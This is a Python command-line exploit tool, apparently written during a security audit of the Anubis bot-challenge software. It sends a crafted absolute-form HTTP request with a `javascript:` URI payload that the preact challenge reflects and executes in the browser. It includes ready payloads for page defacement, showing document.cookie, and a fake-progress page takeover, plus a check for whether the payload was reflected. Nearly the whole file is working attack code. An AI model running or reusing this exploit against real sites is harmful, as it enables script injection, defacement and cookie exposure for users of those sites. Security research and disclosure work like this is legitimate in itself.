#!/usr/bin/env python3
"""Anubis Suicide — preact `javascript:` XSS injector CLI.

Sends the Additional Findings 18 payload: an HTTP/1.1 absolute-form request
target whose scheme is `javascript:` and whose userinfo contains a
percent-encoded newline plus JavaScript. If the target policy selects the
`preact` challenge, Anubis embeds that URL in `preact_info.redir`; the bundled
preact client later executes it via `window.location.href`.

Authorized targets only. Use `--dry-run` to print the raw request without
sending it, and `--list-examples` to see built-in payloads.

Examples:
    python3 xss_cli.py --target http://127.0.0.1:8080 --dry-run
    python3 xss_cli.py --target http://127.0.0.1:8080 --example pwned
    python3 xss_cli.py --target http://127.0.0.1:8080 --example monika
    python3 xss_cli.py --target http://127.0.0.1:8080 --example title \
        --path /admin --host allowed.example --save-html /tmp/anubis-xss.html
    python3 xss_cli.py --list-examples
"""

from __future__ import annotations

import argparse
import json
import re
import sys
from pathlib import Path
from urllib.parse import quote, unquote, urlsplit

import exploits as ex
from monika_payload import build_monika_payload

# Safe characters left unescaped in the URI userinfo payload. Slashes are
# always escaped so the trailing `%2F%2F` terminator stays unambiguous.
USERINFO_SAFE = "'=().;,_-!~*"

EXAMPLES: dict[str, tuple[str | None, str]] = {
    "pwned": (
        "document.body.innerHTML='PWNED'",
        "Replace the challenge page body with PWNED (the docs PoC).",
    ),
    "title": (
        "document.title='ANUBIS_XSS'",
        "Change the challenge page title.",
    ),
    "marker": (
        "document.documentElement.dataset.anubisXss='1'",
        "Set a harmless DOM marker (does not alter visible page content).",
    ),
    "origin": (
        "document.body.innerText=location.origin",
        "Print the origin the injected script is running in.",
    ),
    "cookie": (
        "document.body.innerText=document.cookie",
        "Display non-HttpOnly cookies visible to the challenge-page origin.",
    ),
    "monika": (
        None,
        "Fake Anubis hash progress -> negative countdown -> DDLC Act 3 Monika "
        "takeover (embedded CG, pink/white textbox, fonts, music); when done it "
        "solves the real preact challenge and continues to the protected page.",
    ),
}


def get_example_payload(name: str) -> str:
    payload = EXAMPLES[name][0]
    if payload is None:
        return build_monika_payload()
    return payload


def short_payload(payload: str, limit: int = 240) -> str:
    if len(payload) <= limit:
        return payload
    return "%s ... <%d chars total>" % (payload[:limit], len(payload))


def build_payload_uri(payload: str, path: str) -> str:
    """Build `javascript://%0A<payload>%2F%2F@x<path>`."""
    if not path.startswith("/"):
        path = "/" + path
    encoded = quote(payload, safe=USERINFO_SAFE)
    # `//` at the start of a javascript: URL is treated as an empty host /
    # line comment; `%2F%2F` becomes `//` in the decoded userinfo and comments
    # out the trailing `@x...` authority/path/result parameter in the browser.
    return f"javascript://%0A{encoded}%2F%2F@x{path}"


def build_request(args: argparse.Namespace, target: ex.Target, payload: str) -> ex.RawRequest:
    absolute_target = build_payload_uri(payload, args.path).encode("ascii")
    headers = [
        ex._h("User-Agent", args.user_agent or "Mozilla/5.0 anubis-xss-cli"),
        ex._h("Accept", b"text/html"),
    ]
    if args.real_ip:
        headers.append(ex._h("X-Real-IP", args.real_ip))
    for raw_header in args.header or []:
        name, sep, value = raw_header.partition(":")
        if not sep:
            raise ValueError(f"--header must be 'Name: value', got {raw_header!r}")
        headers.append(ex._h(name.strip(), value.strip()))
    if args.host:
        headers.append(ex._h("Host", args.host))
    return ex.RawRequest(b"GET", absolute_target, headers, label="preact-xss")


def raw_wire(req: ex.RawRequest, target: ex.Target) -> bytes:
    """Render the same HTTP/1.1 bytes send_raw would put on the wire."""
    have_host = any(k.lower() == b"host" for k, _ in req.headers)
    lines = [req.method + b" " + req.path + b" HTTP/1.1\r\n"]
    if not have_host:
        lines.append(b"Host: " + target.host_header + b"\r\n")
    for k, v in req.headers:
        lines.append(k + b": " + v + b"\r\n")
    if req.body and not any(k.lower() == b"content-length" for k, _ in req.headers):
        lines.append(b"Content-Length: " + str(len(req.body)).encode() + b"\r\n")
    lines.append(b"Connection: close\r\n\r\n")
    return b"".join(lines) + req.body


def extract_preact_info(body: bytes) -> dict | None:
    """Extract the JSON object from <script id="preact_info">."""
    m = re.search(rb'id="preact_info"[^>]*>\s*(\{.*?\})\s*</script>', body, re.S)
    if not m:
        return None
    try:
        value = json.loads(m.group(1).decode("utf-8", "replace"))
    except (ValueError, TypeError):
        return None
    return value if isinstance(value, dict) else None


def check_reflection(body: bytes, payload: str) -> tuple[bool, dict | None, str]:
    info = extract_preact_info(body)
    if not info:
        return False, None, "no preact_info JSON script in response (is the target using the preact challenge?)"
    redir = str(info.get("redir", ""))
    parsed = urlsplit(redir)
    decoded = unquote(redir)
    has_scheme = parsed.scheme.lower() == "javascript"
    has_payload = payload in decoded
    has_userinfo = "@" in decoded.split(":", 1)[1] if ":" in decoded else False
    if has_scheme and has_payload:
        return True, info, f"javascript: scheme reflected with payload (userinfo={has_userinfo})"
    return False, info, f"preact_info present but scheme={parsed.scheme!r}, payload_match={has_payload}"


def print_examples() -> None:
    print("Built-in XSS examples:\n")
    for name, (payload, description) in EXAMPLES.items():
        print(f"  {name:<8} {description}")
        if payload is None:
            print("           payload: <embedded DDLC Monika takeover from monika_assets/>")
        else:
            print(f"           payload: {short_payload(payload, 500)}")
    print("\nCustom payload: --payload \"document.body.innerHTML='X'\"")
    print("Each example is injected into the javascript: URI userinfo as:")
    print("  javascript://%0A<payload>%2F%2F@x<path>")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Inject the Anubis preact `javascript:` absolute-form XSS payload.",
        epilog="Authorized targets only.",
    )
    parser.add_argument("--target", "-t", help="Base URL of the Anubis instance, e.g. http://127.0.0.1:8080")
    group = parser.add_mutually_exclusive_group()
    group.add_argument("--example", "-e", choices=sorted(EXAMPLES), default="pwned",
                       help="Built-in payload example (default: pwned)")
    group.add_argument("--payload", help="Custom JavaScript payload (overrides --example)")
    parser.add_argument("--path", default="/protected",
                        help="Path used in the absolute-form target (default: /protected)")
    parser.add_argument("--host", help="Override the Host header (e.g. allowed.example)")
    parser.add_argument("--real-ip", help="Set X-Real-IP header")
    parser.add_argument("--user-agent", help="Override User-Agent")
    parser.add_argument("--header", action="append", metavar="NAME:VALUE",
                        help="Extra header; may be repeated")
    parser.add_argument("--timeout", type=float, default=15.0, help="Socket timeout in seconds (default: 15)")
    parser.add_argument("--insecure", "-k", action="store_true", help="Do not verify TLS certificates")
    parser.add_argument("--dry-run", action="store_true", help="Print the raw request without sending it")
    parser.add_argument("--save-html", metavar="FILE", help="Save the challenge response HTML to FILE")
    parser.add_argument("--json", action="store_true", help="Print a JSON summary on stdout")
    parser.add_argument("--list-examples", action="store_true", help="List built-in payloads and exit")
    args = parser.parse_args(argv)

    if args.list_examples:
        print_examples()
        return 0
    if not args.target:
        parser.error("--target is required (or use --list-examples)")

    try:
        payload = args.payload if args.payload is not None else get_example_payload(args.example)
        target = ex.Target.parse(args.target)
        req = build_request(args, target, payload)
    except (ValueError, OSError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2

    wire = raw_wire(req, target)
    decoded_target = unquote(req.path.decode("ascii", "replace"))
    payload_name = args.example if args.payload is None else "custom"
    payload_label = f"{payload_name} ({len(payload)} bytes)"
    if len(payload) <= 240:
        payload_label += f": {payload}"
    decoded_summary = short_payload(decoded_target, 400)

    if args.dry_run:
        print(f"# target: {target.url()}")
        print(f"# payload: {payload_label}")
        print(f"# decoded userinfo target: {decoded_summary}")
        sys.stdout.flush()
        sys.stdout.buffer.write(wire)
        return 0

    resp = ex.send_raw(target, req, timeout=args.timeout, verify_tls=not args.insecure)
    reflected, info, reason = check_reflection(resp.body, payload)
    status = resp.status
    if args.save_html:
        Path(args.save_html).write_bytes(resp.body)

    req_path_text = req.path.decode("ascii", "replace")
    request_line = f"{req.method.decode()} {req_path_text} HTTP/1.1"
    if len(request_line) > 4096:
        request_line = (
            f"{req.method.decode()} {short_payload(req_path_text, 400)} HTTP/1.1 "
            f"<{len(req_path_text)} target bytes>"
        )
    summary = {
        "target": target.url(),
        "request_line": request_line,
        "request_target_bytes": len(req.path),
        "payload_name": payload_name,
        "payload_bytes": len(payload),
        "payload": payload if len(payload) <= 4096 else f"<omitted {len(payload)}-byte payload>",
        "decoded_userinfo_target": decoded_summary,
        "status": status,
        "status_line": resp.status_line,
        "bytes": resp.total_bytes,
        "elapsed_ms": round(resp.elapsed_ms, 2),
        "error": resp.error,
        "preact_info": info,
        "xss_reflected": reflected,
        "reason": reason,
        "saved_html": str(args.save_html) if args.save_html else None,
    }
    if args.json:
        print(json.dumps(summary, indent=2, ensure_ascii=False))
    else:
        print(f"Target:   {target.url()}")
        print(f"Payload:  {payload_label}")
        print(f"Decoded:  {decoded_summary}")
        print(f"Response: {resp.status_line or '(no response)'}"
              f"  bytes={resp.total_bytes}  time={resp.elapsed_ms:.1f}ms")
        if resp.error:
            print(f"Error:    {resp.error}")
        if info is not None:
            print(f"preact_info.redir: {str(info.get('redir', ''))[:200]}")
        print(f"Reflected: {'YES' if reflected else 'NO'} — {reason}")
        if args.save_html:
            print(f"Saved HTML: {args.save_html}")

    if resp.error:
        return 1
    if not reflected:
        print("Hint: the target must be a preact challenge rule; check --path/--host and the "
              "policy's selected challenge algorithm.", file=sys.stderr)
        return 3
    print(
        "Note: this CLI verifies server-side reflection; load the saved HTML in a browser "
        "or replay it against the site origin to execute the injected JavaScript.",
        file=sys.stderr if args.json else sys.stdout,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
